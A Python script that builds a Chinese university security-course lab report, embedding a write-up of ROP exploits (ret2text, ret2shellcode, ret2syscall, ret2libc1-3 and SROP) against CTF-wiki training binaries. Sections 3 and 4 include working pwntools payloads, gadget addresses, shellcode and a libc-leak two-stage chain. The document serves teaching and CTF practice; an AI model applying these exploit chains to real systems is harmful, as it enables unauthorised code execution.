"""生成实验 2A 报告（docx）。

用法：
    python tools/make_report.py --name 尹京鹏 --sid 202628015059026 \
        --git https://github.com/yjpzuishuai/ucas-ex2a
"""
from __future__ import annotations

import argparse
import os
import re

from docx import Document
from docx.enum.table import WD_TABLE_ALIGNMENT
from docx.enum.text import WD_ALIGN_PARAGRAPH
from docx.oxml import OxmlElement
from docx.oxml.ns import qn
from docx.shared import Cm, Pt, RGBColor

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
DOCS = os.path.join(ROOT, "docs")
FIG = os.path.join(DOCS, "figures")
LOGS = os.path.join(DOCS, "logs")

INLINE_RE = re.compile(r"(\*\*.+?\*\*|`[^`]+?`)")
FIGURE_COUNTER = [0]
TABLE_COUNTER = [0]


def set_run_font(run, name="Times New Roman", east="宋体", size=None, bold=None, color=None):
    run.font.name = name
    rpr = run._element.get_or_add_rPr()
    rfonts = rpr.find(qn("w:rFonts"))
    if rfonts is None:
        rfonts = OxmlElement("w:rFonts")
        rpr.append(rfonts)
    rfonts.set(qn("w:ascii"), name)
    rfonts.set(qn("w:hAnsi"), name)
    rfonts.set(qn("w:eastAsia"), east)
    if size is not None:
        run.font.size = Pt(size)
    if bold is not None:
        run.bold = bold
    if color is not None:
        run.font.color.rgb = RGBColor.from_string(color)


def add_runs(paragraph, text, size=10.5, bold=False, color=None):
    for part in INLINE_RE.split(text):
        if not part:
            continue
        if part.startswith("**") and part.endswith("**"):
            run = paragraph.add_run(part[2:-2])
            set_run_font(run, east="宋体", size=size, bold=True, color=color)
        elif part.startswith("`") and part.endswith("`"):
            run = paragraph.add_run(part[1:-1])
            set_run_font(run, name="Consolas", east="宋体", size=size - 0.5, bold=bold, color="9C2A2A")
        else:
            run = paragraph.add_run(part)
            set_run_font(run, east="宋体", size=size, bold=bold, color=color)


def para(doc, text="", size=10.5, bold=False, align=None, color=None, space_after=5,
         style=None, first_line=True):
    paragraph = doc.add_paragraph(style=style)
    paragraph.paragraph_format.space_after = Pt(space_after)
    paragraph.paragraph_format.line_spacing = 1.35
    if first_line and align is None and style is None:
        paragraph.paragraph_format.first_line_indent = Cm(0.74)
    if align is not None:
        paragraph.alignment = align
    add_runs(paragraph, text, size=size, bold=bold, color=color)
    return paragraph


def heading(doc, text, level=1):
    item = doc.add_heading(level=level)
    item.paragraph_format.space_before = Pt(12 if level == 1 else 8)
    item.paragraph_format.space_after = Pt(6)
    run = item.add_run(text)
    set_run_font(run, east="黑体", size={1: 17, 2: 14, 3: 12}.get(level, 11),
                 bold=True, color="1F3864")
    return item


def bullets(doc, items, numbered=False):
    style = "List Number" if numbered else "List Bullet"
    for text in items:
        paragraph = doc.add_paragraph(style=style)
        paragraph.paragraph_format.space_after = Pt(2)
        paragraph.paragraph_format.line_spacing = 1.3
        add_runs(paragraph, text)


def shade(cell, fill):
    tc_pr = cell._tc.get_or_add_tcPr()
    shd = OxmlElement("w:shd")
    shd.set(qn("w:fill"), fill)
    tc_pr.append(shd)


def table(doc, headers, rows, widths=None, font_size=9, caption=None, header_fill="DCE6F1"):
    if caption:
        TABLE_COUNTER[0] += 1
        cap = doc.add_paragraph()
        cap.alignment = WD_ALIGN_PARAGRAPH.CENTER
        cap.paragraph_format.space_before = Pt(4)
        cap.paragraph_format.space_after = Pt(2)
        cap.paragraph_format.keep_with_next = True
        add_runs(cap, f"表 {TABLE_COUNTER[0]}  {caption}", size=9, bold=True, color="444444")
    result = doc.add_table(rows=1, cols=len(headers))
    result.style = "Table Grid"
    result.alignment = WD_TABLE_ALIGNMENT.CENTER
    result.autofit = True
    header_cells = result.rows[0].cells
    tr_pr = result.rows[0]._tr.get_or_add_trPr()
    tbl_header = OxmlElement("w:tblHeader")
    tbl_header.set(qn("w:val"), "true")
    tr_pr.append(tbl_header)
    for index, header in enumerate(headers):
        cell = header_cells[index]
        shade(cell, header_fill)
        paragraph = cell.paragraphs[0]
        paragraph.alignment = WD_ALIGN_PARAGRAPH.CENTER
        run = paragraph.add_run(header)
        set_run_font(run, east="黑体", size=font_size, bold=True)
        if widths:
            cell.width = Cm(widths[index])
    for row in rows:
        cells = result.add_row().cells
        for index, value in enumerate(row):
            paragraph = cells[index].paragraphs[0]
            paragraph.paragraph_format.line_spacing = 1.15
            text = str(value)
            if "\n" in text:
                for line_index, line in enumerate(text.split("\n")):
                    run = paragraph.add_run(line)
                    set_run_font(run, east="宋体", size=font_size)
                    if line_index < len(text.split("\n")) - 1:
                        run.add_break()
            else:
                run = paragraph.add_run(text)
                set_run_font(run, east="宋体", size=font_size)
            if widths:
                cells[index].width = Cm(widths[index])
    for row in result.rows:
        tr_pr = row._tr.get_or_add_trPr()
        cant_split = OxmlElement("w:cantSplit")
        tr_pr.append(cant_split)
    doc.add_paragraph().paragraph_format.space_after = Pt(2)
    return result


def code_block(doc, text, size=8.5):
    result = doc.add_table(rows=1, cols=1)
    result.style = "Table Grid"
    cell = result.cell(0, 0)
    tr_pr = result.rows[0]._tr.get_or_add_trPr()
    cant_split = OxmlElement("w:cantSplit")
    tr_pr.append(cant_split)
    shade(cell, "F7F7F7")
    paragraph = cell.paragraphs[0]
    paragraph.paragraph_format.line_spacing = 1.0
    paragraph.paragraph_format.space_after = Pt(0)
    lines = text.strip("\n").split("\n")
    for index, line in enumerate(lines):
        run = paragraph.add_run(line if line else " ")
        set_run_font(run, name="Consolas", east="宋体", size=size, color="333333")
        if index < len(lines) - 1:
            run.add_break()
    doc.add_paragraph().paragraph_format.space_after = Pt(2)
    return result


def figure(doc, filename, caption, width=16.0):
    path = filename if os.path.isabs(filename) else os.path.join(FIG, filename)
    if not os.path.exists(path):
        para(doc, f"[缺少图片：{filename}]", color="FF0000")
        return
    FIGURE_COUNTER[0] += 1
    doc.add_picture(path, width=Cm(width))
    doc.paragraphs[-1].alignment = WD_ALIGN_PARAGRAPH.CENTER
    doc.paragraphs[-1].paragraph_format.keep_with_next = True
    doc.paragraphs[-1].paragraph_format.space_after = Pt(2)
    cap = doc.add_paragraph()
    cap.alignment = WD_ALIGN_PARAGRAPH.CENTER
    cap.paragraph_format.space_before = Pt(2)
    cap.paragraph_format.space_after = Pt(8)
    add_runs(cap, f"图 {FIGURE_COUNTER[0]}  {caption}", size=9, color="555555")


def add_field(paragraph, instruction, placeholder=""):
    run = paragraph.add_run()
    begin = OxmlElement("w:fldChar")
    begin.set(qn("w:fldCharType"), "begin")
    instr = OxmlElement("w:instrText")
    instr.set(qn("xml:space"), "preserve")
    instr.text = instruction
    separate = OxmlElement("w:fldChar")
    separate.set(qn("w:fldCharType"), "separate")
    text = OxmlElement("w:t")
    text.text = placeholder
    end = OxmlElement("w:fldChar")
    end.set(qn("w:fldCharType"), "end")
    run._r.append(begin)
    run._r.append(instr)
    run._r.append(separate)
    run._r.append(text)
    run._r.append(end)


def add_toc(doc):
    paragraph = doc.add_paragraph()
    add_field(paragraph, r'TOC \o "1-2" \h \z \u', "右键选择“更新域”生成目录")


def add_page_number(section):
    footer = section.footer
    paragraph = footer.paragraphs[0]
    paragraph.alignment = WD_ALIGN_PARAGRAPH.CENTER
    run = paragraph.add_run("第 ")
    set_run_font(run, size=9, color="666666")
    add_field(paragraph, "PAGE", "1")
    run = paragraph.add_run(" 页")
    set_run_font(run, size=9, color="666666")


def setup(doc):
    section = doc.sections[0]
    section.page_width = Cm(21)
    section.page_height = Cm(29.7)
    section.top_margin = Cm(2.4)
    section.bottom_margin = Cm(2.2)
    section.left_margin = Cm(2.5)
    section.right_margin = Cm(2.5)
    section.different_first_page_header_footer = True

    normal = doc.styles["Normal"]
    normal.font.name = "Times New Roman"
    normal.font.size = Pt(10.5)
    normal.element.get_or_add_rPr().get_or_add_rFonts().set(qn("w:eastAsia"), "宋体")

    for level in (1, 2, 3):
        style = doc.styles[f"Heading {level}"]
        style.font.name = "Times New Roman"
        style.font.size = Pt({1: 17, 2: 14, 3: 12}[level])
        style.font.bold = True
        style.element.get_or_add_rPr().get_or_add_rFonts().set(qn("w:eastAsia"), "黑体")

    header = section.header.paragraphs[0]
    header.alignment = WD_ALIGN_PARAGRAPH.RIGHT
    run = header.add_run("《软件与系统安全》实验 2A 报告")
    set_run_font(run, size=9, color="777777")
    add_page_number(section)


def cover(doc, name, sid, git):
    for _ in range(3):
        doc.add_paragraph()
    title = doc.add_paragraph()
    title.alignment = WD_ALIGN_PARAGRAPH.CENTER
    run = title.add_run("《软件与系统安全》")
    set_run_font(run, east="黑体", size=22, bold=True, color="1F3864")

    title = doc.add_paragraph()
    title.alignment = WD_ALIGN_PARAGRAPH.CENTER
    run = title.add_run("实验 2A 实验报告")
    set_run_font(run, east="黑体", size=30, bold=True, color="1F3864")

    doc.add_paragraph()
    subtitle = doc.add_paragraph()
    subtitle.alignment = WD_ALIGN_PARAGRAPH.CENTER
    run = subtitle.add_run("基于栈溢出的 ROP 利用\nret2text / ret2shellcode / ret2syscall / ret2libc1-3 / SROP")
    set_run_font(run, east="黑体", size=15, bold=True, color="2E5597")

    for _ in range(6):
        doc.add_paragraph()

    for label, value in (("姓　　名", name), ("学　　号", sid),
                         ("单　　位", "中国科学院大学"), ("日　　期", "2026 年 12 月")):
        paragraph = doc.add_paragraph()
        paragraph.alignment = WD_ALIGN_PARAGRAPH.CENTER
        run = paragraph.add_run(f"{label}：{value}")
        set_run_font(run, east="宋体", size=14)

    doc.add_paragraph()
    paragraph = doc.add_paragraph()
    paragraph.alignment = WD_ALIGN_PARAGRAPH.CENTER
    run = paragraph.add_run(f"Git 仓库：{git}")
    set_run_font(run, east="宋体", size=10.5, color="555555")
    doc.add_page_break()


def build(args) -> str:
    doc = Document()
    setup(doc)
    cover(doc, args.name, args.sid, args.git)

    heading(doc, "摘要", 1)
    para(doc,
         "本报告完成实验 2A 的六道基础 ROP 题（ret2text、ret2shellcode、ret2syscall、"
         "ret2libc1、ret2libc2、ret2libc3），并选择 CTF-wiki 高级 ROP 中的 SROP 作为 4 页以上的"
         "复现与原理分析。所有利用均在 Ubuntu 22.04（x86-64 内核、glibc 2.35）的 32 位兼容环境中"
         "用 pwntools 实际打通，能够稳定获得 shell。报告首先回顾 32 位 cdecl 栈帧、ELF 保护机制与 "
         "PLT/GOT 延迟绑定；随后逐题给出保护检查、漏洞点、偏移推导、利用链和运行结果；最后以 2016 "
         "春秋杯 smallest 为例，完整分析 signal 机制、Signal Frame 布局、read 返回值控制 rax、"
         "栈地址泄露、sigreturn 与 execve 的构造，并记录了现代 pwntools 帧长度变化和 read 时序竞争"
         "两个实际踩坑点。")
    para(doc, "**关键词**：栈溢出；ROP；ret2libc；SROP；sigreturn；pwntools；CTF-wiki",
         first_line=False)
    doc.add_page_break()

    heading(doc, "目录", 1)
    add_toc(doc)
    doc.add_page_break()

    # 1
    heading(doc, "1  实验目标、环境与完成情况", 1)
    heading(doc, "1.1  实验目标", 2)
    para(doc,
         "按照《实验 2 讲解 2026》的要求，实验 2A 需要完成给定的 ROP 攻击并写出 Writeup："
         "复现课堂上讲授的 4~5 种 ROP 利用；从 CTF-wiki 的中级或高级 ROP 中任选一题，"
         "写出正文 4 页以上的分析报告。本实验选择复现全部 6 道基础题，并选择高级 ROP 中的 "
         "SROP（Sigreturn Oriented Programming）作为拓展题目。")
    bullets(doc, [
         "理解 ELF 的结构、装入过程与 32 位进程虚拟地址空间；",
         "理解 RELRO、Stack Canary、ASLR、PIE、NX 等编译/链接期与运行期保护；",
         "掌握栈溢出偏移计算、gadget 搜索、ROP 链构造与 pwntools 利用脚本编写；",
         "理解 ret2libc 的 PLT/GOT 泄露与 libc 基址计算；",
         "理解 signal 机制与 SROP 的 sigreturn 帧伪造，完成高级 ROP 复现。",
    ])

    heading(doc, "1.2  实验环境", 2)
    table(doc,
          ["项目", "版本 / 配置"],
          [["操作系统", "Windows 11 + WSL2 Ubuntu 22.04.5 LTS"],
           ["内核", "Linux 6.18.33.2-microsoft-standard-WSL2（x86-64）"],
           ["编译/链接", "gcc 11.4.0，binutils 2.38，patchelf"],
           ["32 位运行库", "libc6-i386 / libc6-dev-i386，glibc 2.35（/lib32/libc.so.6）"],
           ["利用框架", "pwntools（Python 3.10），ROPgadget 7.7，LIEF 1.0"],
           ["调试/观测", "objdump、readelf、strace；checksec 由 pwntools ELF.checksec() 提供"],
           ["靶程序", "CTF-wiki ctf-challenges 仓库中的官方题目二进制"]],
          widths=[4.0, 11.5], caption="实验环境")
    para(doc,
         "需要特别说明的是，本次实验运行在较新的 Ubuntu 22.04 上。现代内核会严格按照 ELF 程序头"
         "映射内存，不再默认存在可写且可执行的数据段；这与 2013—2016 年题目所假设的旧内核环境不同。"
         "因此，ret2shellcode 题目在保持代码、地址、偏移完全不变的前提下，使用 LIEF 仅把官方二进制的"
         "数据 LOAD 段权限恢复为 RWE，另存为 `ret2shellcode_rwx`，以等价方式还原题目预期的实验环境；"
         "报告 3.2 节会给出对比与说明。其余题目不需要修改二进制。")

    heading(doc, "1.3  靶程序与源码来源", 2)
    para(doc,
         "靶程序全部来自 CTF-wiki 的公开仓库 `ctf-wiki/ctf-challenges`，与课堂 PPT 中使用的题目一致。"
         "`src/fetch_binaries.sh` 给出了每个文件的下载地址与校验流程，`src/vuln/` 保留了题目原始 C 源码，"
         "`src/bin/` 为实际使用的二进制。`src/exp/` 为自行编写的 pwntools 利用脚本，未直接复制仓库中的 "
         "exploit.py。")
    table(doc,
          ["题目", "二进制", "源码", "关键特征"],
          [["ret2text", "bin/ret2text", "vuln/ret2text.c", "secure() 内有 system(\"/bin/sh\")"],
           ["ret2shellcode", "bin/ret2shellcode_rwx", "vuln/ret2shellcode.c", "buf2 在 .bss，strncpy 复制"],
           ["ret2syscall", "bin/ret2syscall", "vuln/ret2syscall.c", "静态链接，无 system，有 /bin/sh"],
           ["ret2libc1", "bin/ret2libc1", "vuln/ret2libc1.c", "system@plt + rodata 中的 /bin/sh"],
           ["ret2libc2", "bin/ret2libc2", "vuln/ret2libc2.c", "有 system@plt，无 /bin/sh"],
           ["ret2libc3", "bin/ret2libc3", "vuln/ret2libc3.c", "无 system、无 /bin/sh，需泄露 libc"],
           ["SROP", "bin/smallest", "vuln/smallest.S", "x86-64 静态，仅 read(0,rsp,0x400); ret"]],
          widths=[2.6, 4.3, 4.0, 5.0], caption="靶程序与源码对应关系")

    heading(doc, "1.4  完成情况", 2)
    table(doc,
          ["要求", "完成情况", "证据"],
          [["复现 4~5 种基础 ROP", "完成 6 种：ret2text、ret2shellcode、ret2syscall、ret2libc1/2/3",
            "3.1—3.6 节；docs/logs/*.log"],
           ["每题写出 Writeup", "每题包含保护、漏洞、偏移、链、结果", "本报告第 3 章"],
           ["CTF-wiki 中/高级 ROP 任选一题", "选择高级 ROP 的 SROP（smallest）",
            "第 4 章，正文超过 4 页"],
           ["代码开源、Git 有完整记录", f"仓库：{args.git}", "提交前推送 Git"],
           ["演示视频", "提供真人讲解视频，按实验要求命名",
            "提交包根目录的 ex2A_play.mp4"]],
          widths=[4.8, 7.0, 4.5], caption="实验要求完成情况")

    # 2
    heading(doc, "2  背景与原理", 1)
    heading(doc, "2.1  32 位函数调用与栈帧", 2)
    para(doc,
         "IA-32 的 System V ABI 使用 cdecl 调用约定：参数从右向左压栈，调用者负责在返回后清理栈。"
         "`call func` 等价于先 `push NEXT_INS` 再 `jmp func`；进入 callee 后，序言执行 "
         "`push ebp; mov ebp, esp; sub esp, N`，尾声执行 `mov esp, ebp; pop ebp; ret`。"
         "局部变量通常用 `[ebp-0x..]` 相对寻址，因此 ebp 是定位缓冲区与返回地址的关键坐标。")
    figure(doc, "stack_layout.png",
           "32 位栈溢出布局：缓冲区到 ebp 为 0x6c 字节，再加 4 字节 saved ebp 即到返回地址", 14.5)
    para(doc,
         "在六道基础题中，main 的缓冲区都通过 `gets` 读入，且没有长度限制。用 objdump 可以看到 "
         "`lea eax,[esp+0x1c]`（或 `lea eax,[ebp-0x6c]`）这样的取地址指令；在 `call gets` 处下断点，"
         "读出 ebp 与缓冲区地址，即可得到 `ebp - buf = 0x6c`，于是覆盖返回地址需要 "
         "`0x6c + 4 = 112` 字节。这个偏移与课堂 PPT 中 `0xffffd2d8 - 0xffffd26c = 0x6c` 的结论一致。")

    heading(doc, "2.2  ELF 保护机制", 2)
    table(doc,
          ["保护", "作用", "对本实验的影响"],
          [["RELRO", "重定位表只读；Partial 时 GOT 可写", "六题均为 Partial RELRO，GOT 可被改写"],
           ["Canary", "栈帧中插入 cookie，返回前校验", "六题均未开启，可直接覆盖返回地址"],
           ["NX / DEP", "数据页不可执行", "ret2text/ret2syscall/ret2libc 必须复用代码或系统调用"],
           ["ASLR", "随机化栈、堆、mmap、libc 基址", "ret2libc3 需泄露 libc 基址；SROP 需泄露栈地址"],
           ["PIE", "随机化 text/data/bss 基址", "六题均为 No PIE，代码与 bss 地址固定"]],
          widths=[2.8, 6.0, 7.0], caption="二进制保护机制及其影响")
    para(doc,
         "`checksec` 的结果由 pwntools 的 `ELF.checksec()` 给出，完整输出保存在 "
         "`docs/logs/protections.log`。六道 32 位题的保护组合基本是“Partial RELRO + No Canary + NX + "
         "No PIE”，这也是最经典的 ROP 教学环境：栈不可执行迫使攻击者复用已有代码，但没有 PIE 又让"
         "代码地址固定，因而非常适合练习 gadget 链。")

    heading(doc, "2.3  ROP 与 gadget", 2)
    para(doc,
         "ROP 的核心是“借码执行”：既然数据段不可执行，就从代码段中寻找以 `ret` 结尾的短指令序列"
         "（gadget），把它们的地址依次布置在栈上。每次 `ret` 都会从栈顶弹出一个地址并跳转，于是"
         "栈上的数据就变成了程序计数器序列。常见 gadget 包括 `pop eax; ret`、`pop edx; pop ecx; "
         "pop ebx; ret`、`int 0x80`、`syscall; ret` 等。寻找工具为 ROPgadget，例如：")
    code_block(doc, """ROPgadget --binary bin/ret2syscall --only "pop|ret"
ROPgadget --binary bin/ret2syscall --only "int" | grep "int 0x80"
ROPgadget --binary bin/ret2libc2 --only "pop|ret" | grep "pop ebx ; ret\"""")
    para(doc,
         "找到 gadget 后，还要保证栈布局与 gadget 的弹栈顺序严格一致。例如 "
         "`pop edx; pop ecx; pop ebx; ret` 会依次从栈上取走 3 个 dword，因此 payload 中必须按 "
         "edx、ecx、ebx 的顺序填写。任何一个顺序错误都会让寄存器得到错误的值，最终在 `int 0x80` "
         "或 `system` 中崩溃。")

    heading(doc, "2.4  PLT / GOT 与延迟绑定", 2)
    para(doc,
         "动态链接的程序在编译时并不知道 libc 的加载基址，因此对外部函数的调用先跳到 PLT 表项。"
         "PLT 表项第一次执行时会把符号索引和 GOT[1] 压栈，然后调用动态链接器；链接器解析出真实地址，"
         "写入 GOT 表项。之后再次调用同一函数时，PLT 直接通过 GOT 跳转，不再解析。")
    figure(doc, "plt_got.png", "PLT/GOT 延迟绑定与 libc 基址泄露的关系", 15.5)
    para(doc,
         "ret2libc3 正是利用这一点：`puts@got` 中保存的是 libc 中 `puts` 的运行时地址；只要让程序"
         "执行 `puts(puts@got)`，就能把该地址打印出来。用本地 libc 的符号偏移相减，即可得到 libc 基址，"
         "进而得到 `system` 与 `/bin/sh` 的地址。")

    # 3
    doc.add_page_break()
    heading(doc, "3  基础 ROP 题解", 1)
    para(doc,
         "本章六道题的利用脚本位于 `src/exp/`，运行日志位于 `docs/logs/`。所有脚本都用 "
         "`prove_shell()` 向 shell 发送 `echo PWNED_2A; id; exit`，只有实际拿到 shell 并执行命令"
         "才会输出 `PWNED_2A`，以避免“程序崩溃但看起来像成功”的误判。")

    # 3.1
    heading(doc, "3.1  ret2text", 2)
    para(doc,
         "**保护与漏洞**：`checksec` 显示 Partial RELRO、No Canary、NX enabled、No PIE。main 中 "
         "`gets(buf)` 无长度限制；`secure()` 中存在 `system(\"/bin/sh\")` 的可复用代码。")
    para(doc,
         "**关键地址**：`secure` 的入口为 0x080485fd，但真正需要跳转的是 0x0804863a：")
    code_block(doc, """0804863a:  c7 04 24 63 87 04 08   mov DWORD PTR [esp], 0x8048763  ; "/bin/sh"
08048641:  e8 4a fe ff ff         call 0x8048490 <system@plt>""")
    para(doc,
         "如果跳到 `secure` 入口，会先执行 `scanf` 并要求输入随机数，反而增加不确定性；直接跳到 "
         "0x0804863a，栈顶已经指向 `/bin/sh`，`call system` 会把它当作参数。")
    para(doc, "**利用链**：112 字节填充 + `p32(0x0804863a)`。")
    code_block(doc, """OFFSET = 0x6C + 4
SYSTEM_CALL_SITE = 0x0804863A
payload = b"A" * OFFSET + p32(SYSTEM_CALL_SITE)""")
    para(doc,
         "**结果**：脚本执行后输出 `PWNED_2A` 与 `uid=0(root)`，说明成功进入 shell。")
    figure(doc, "term_ret2text.png", "ret2text 实际运行结果", 14.5)

    # 3.2
    heading(doc, "3.2  ret2shellcode", 2)
    para(doc,
         "**保护与漏洞**：官方 checksec 显示 NX disabled、Stack Executable、RWX: Has RWX segments，"
         "并且 `strncpy(buf2, buf, 100)` 会把输入的前 100 字节复制到 .bss 的 buf2（0x0804a080）。"
         "因此可以把 shellcode 放进 buf2，再把返回地址覆盖为 buf2。")
    para(doc,
         "**现代内核适配**：在 Ubuntu 22.04 上，官方二进制的数据 LOAD 段实际只有 RW 权限，直接跳 "
         "buf2 会 SIGSEGV。原因是旧内核/旧链接器会把该段映射为 RWX，而现代内核严格按程序头映射。"
         "为了保持代码、地址、偏移不变，本实验用 LIEF 仅修改数据 LOAD 段的 flags 为 RWE，"
         "另存为 `ret2shellcode_rwx`；这与题目预期的“存在一个 rwx 内存区域”等价。另一种现代写法是在"
         "靶程序中调用 `mprotect(buf2_page, 0x1000, 7)`，CTF-wiki 的 ret2shellcode-new 即采用该思路。")
    para(doc,
         "**利用链**：`shellcode`（44 字节）+ 0x90 填充到 112 字节 + `p32(0x0804a080)`。"
         "`strncpy` 只复制前 100 字节，shellcode 长度远小于 100，因此不会被截断。")
    code_block(doc, """shellcode = asm(shellcraft.sh())
payload = shellcode.ljust(0x6C + 4, b"\\x90") + p32(0x0804A080)""")
    figure(doc, "term_ret2shellcode.png", "ret2shellcode 实际运行结果", 14.5)

    # 3.3
    heading(doc, "3.3  ret2syscall", 2)
    para(doc,
         "**保护与漏洞**：静态链接，NX enabled，No PIE；没有 system，也没有可直接执行的 shellcode，"
         "但 rodata/data 中存在 `/bin/sh`（0x080be408）。这时需要直接发起 `execve` 系统调用。")
    para(doc,
         "**寄存器约定**：i386 的系统调用号放在 eax，参数依次放在 ebx、ecx、edx，然后执行 "
         "`int 0x80`。`execve(\"/bin/sh\", NULL, NULL)` 需要 eax=11、ebx=`/bin/sh`、ecx=0、edx=0。")
    table(doc,
          ["gadget / 数据", "地址 / 值", "作用"],
          [["pop eax; ret", "0x080bb196", "设置系统调用号"],
           ["pop edx; pop ecx; pop ebx; ret", "0x0806eb90", "一次设置三个参数"],
           ["int 0x80", "0x08049421", "触发系统调用"],
           ["\"/bin/sh\"", "0x080be408", "execve 的第一个参数"]],
          widths=[6.0, 4.5, 5.0], caption="ret2syscall 使用的 gadget")
    figure(doc, "ret2syscall_chain.png", "ret2syscall 栈布局", 15.5)
    code_block(doc, """payload = flat(
    b"A" * 112,
    POP_EAX, 11,
    POP_EDX_ECX_EBX, 0, 0, BINSH,
    INT_0X80,
)""")
    para(doc,
         "**结果**：execve 成功后进程映像被 `/bin/sh` 替换，`int 0x80` 之后不需要 `ret`；"
         "如果 execve 失败，程序会继续执行 `test eax,eax` 等指令并崩溃，因此必须保证参数完全正确。")
    figure(doc, "term_ret2syscall.png", "ret2syscall 实际运行结果", 14.5)

    # 3.4
    heading(doc, "3.4  ret2libc1", 2)
    para(doc,
         "**保护与漏洞**：NX enabled、No PIE；`secure()` 中有 `system` 调用，但参数是字符串 "
         "`\"shell!?\"`，并非 `/bin/sh`；同时二进制 rodata 中存在全局字符串 `/bin/sh`（0x08048720）。"
         "因此需要自己构造 system 的栈帧。")
    para(doc,
         "**system 的参数位置**：i386 下 system 从 `[esp+4]` 取参数。用 `ret` 进入 system 时，"
         "栈布局是 `[esp]=返回地址占位`、`[esp+4]=参数`，所以 payload 为："
         "112 字节填充 + `system@plt` + 4 字节占位 + `/bin/sh` 地址。")
    figure(doc, "system_frame.png", "通过 ret 进入 system 时的栈帧", 13.5)
    code_block(doc, """payload = flat(
    b"A" * (0x6C + 4),
    0x08048460,      # system@plt
    0xDEADBEEF,      # system 的返回地址（占位）
    0x08048720,      # "/bin/sh"
)""")
    para(doc,
         "**结果**：system 成功执行 `/bin/sh`，脚本获得 shell。system 返回后会跳到 0xdeadbeef，"
         "因此进程最终可能以 SIGSEGV 结束；但 shell 已经执行完 `echo PWNED_2A; id`，利用目标已经达成。")
    figure(doc, "term_ret2libc1.png", "ret2libc1 实际运行结果", 14.5)

    # 3.5
    heading(doc, "3.5  ret2libc2", 2)
    para(doc,
         "**保护与漏洞**：与 ret2libc1 类似，但二进制中删除了 `/bin/sh` 字符串。此时可以先调用 "
         "`gets(buf2)` 把 `/bin/sh` 写入 .bss（0x0804a080），再调用 `system(buf2)`。")
    para(doc,
         "**栈平衡**：gets 返回后，栈上还留着它的参数 buf2；如果直接接 system，system 会把该参数"
         "误当成返回地址。因此需要一个 `pop ebx; ret`（0x0804843d）把 buf2 弹掉，再进入 system。")
    code_block(doc, """payload = flat(
    b"A" * 112,
    GETS_PLT, POP_EBX, BUF2,      # gets(buf2)
    SYSTEM_PLT, 0xDEADBEEF, BUF2,  # system(buf2)
)
sh.sendline(payload)
sh.sendline(b"/bin/sh")""")
    para(doc,
         "**结果**：gets 读入第二行的 `/bin/sh`，system 以 buf2 为参数执行，成功获得 shell。"
         "该题的关键不是“再找一个字符串”，而是理解函数返回后的栈平衡与参数清理。")
    figure(doc, "term_ret2libc2.png", "ret2libc2 实际运行结果", 14.5)

    # 3.6
    heading(doc, "3.6  ret2libc3", 2)
    para(doc,
         "**保护与漏洞**：NX enabled、No PIE；`secure()` 中也没有 system，二进制中也没有 `/bin/sh`。"
         "但程序仍然有 `gets` 和 `puts`，可以先泄露 libc 地址，再二次利用。")
    para(doc,
         "**阶段 1：泄露 libc**。`__libc_start_main` 的 GOT 项在程序启动时已经被解析，里面保存的是"
         "libc 中的真实地址。构造 `puts(__libc_start_main@got)`，并把返回地址设为 main，程序打印出"
         "4 字节地址后会重新进入 main，等待第二次输入。")
    code_block(doc, """# 阶段 1：puts(__libc_start_main@got)，返回 main
stage1 = flat(b"A" * 112, PUTS_PLT, MAIN, GOT_LIBC_START_MAIN)
sh.sendline(stage1)
leak = u32(sh.recvn(4))
libc_base = leak - libc.symbols["__libc_start_main"]""")
    para(doc,
         "**阶段 2：计算并调用 system**。用本地 `/lib32/libc.so.6` 的符号偏移计算 "
         "`system = libc_base + 0x47cd0`、`/bin/sh = libc_base + 0x1b90d5`，再构造第二次溢出。"
         "注意第二次是通过 `ret` 回到 main，栈对齐比正常 `call main` 少 8 字节，缓冲区落在 "
         "ebp-0x64，因此第二阶段偏移为 0x64+4=104，而不是第一阶段的 112。")
    figure(doc, "plt_got.png", "ret2libc3 通过 GOT 泄露 libc 基址", 15.0)
    code_block(doc, """stage2 = flat(b"A" * 104, SYSTEM, 0xDEADBEEF, BINSH)
sh.sendline(stage2)""")
    para(doc,
         "**结果**：日志中可以看到 `__libc_start_main = 0xf7da0560`、`libc base = 0xf7d7f000`、"
         "`system = 0xf7dc6cd0`、`/bin/sh = 0xf7f380d5`，随后成功执行 `PWNED_2A`。")
    figure(doc, "term_ret2libc3.png", "ret2libc3 实际运行结果", 14.5)

    # 4
    doc.add_page_break()
    heading(doc, "4  高级 ROP 复现：SROP", 1)
    heading(doc, "4.1  选题说明与题目条件", 2)
    para(doc,
         "SROP（Sigreturn Oriented Programming）由 Erik Bosman 在 2014 年提出，是 CTF-wiki 高级 "
         "ROP 章节中的代表性技术。它不依赖 libc，也不需要大量 gadget，而是利用 Linux 信号处理机制"
         "中的 `rt_sigreturn` 系统调用：内核会按照用户栈上的 Signal Frame 恢复寄存器上下文，"
         "攻击者只要伪造这个帧，就能一次性设置几乎所有寄存器，从而执行任意系统调用。")
    para(doc,
         "本实验选择 2016 春秋杯的 `smallest` 题目。该程序是 x86-64 静态链接、已 strip，"
         "整个可执行文件只有 6 条指令，功能就是 `read(0, rsp, 0x400); ret`。`checksec` 显示 "
         "No RELRO、No canary、NX enabled、No PIE（0x400000）；没有 libc，也没有 `syscall; ret`"
         "之外的现成 gadget。")
    code_block(doc, """00000000004000b0 <_start>:
  4000b0:  48 31 c0          xor    rax, rax        ; SYS_read = 0
  4000b3:  ba 00 04 00 00    mov    edx, 0x400
  4000b8:  48 89 e6          mov    rsi, rsp
  4000bb:  48 89 c7          mov    rdi, rax
  4000be:  0f 05             syscall
  4000c0:  c3                ret""")
    para(doc,
         "这 6 条指令同时提供了三个关键原语：可控的 read 长度、可控的栈指针、以及 `syscall; ret` "
         "（0x4000be）。由于 read 的返回值会写入 rax，攻击者可以通过控制“读入多少字节”来设置 "
         "rax，从而依次触发 write(1)、rt_sigreturn(15) 与 execve(59)。")

    heading(doc, "4.2  signal 机制与 Signal Frame", 2)
    para(doc,
         "当内核向进程投递信号时，进程会被挂起并进入内核态。内核在用户栈上构造 Signal Frame，"
         "保存被中断时的寄存器、信号掩码、浮点状态等信息，然后跳转到用户注册的 signal handler。"
         "handler 返回时执行 `sigreturn`，内核再从 Signal Frame 恢复上下文，继续原程序。")
    para(doc,
         "关键事实是：Signal Frame 位于用户地址空间，用户可读可写；内核并不记录某个信号对应的"
         "帧到底在哪里，也不校验它是否由自己创建。因此，只要攻击者能控制栈，就可以伪造一个 "
         "Signal Frame，让 `rt_sigreturn` 按攻击者的意愿恢复寄存器。x86-64 下 `rt_sigreturn` 的"
         "系统调用号是 15（0xf），32 位下是 119（0x77）。")
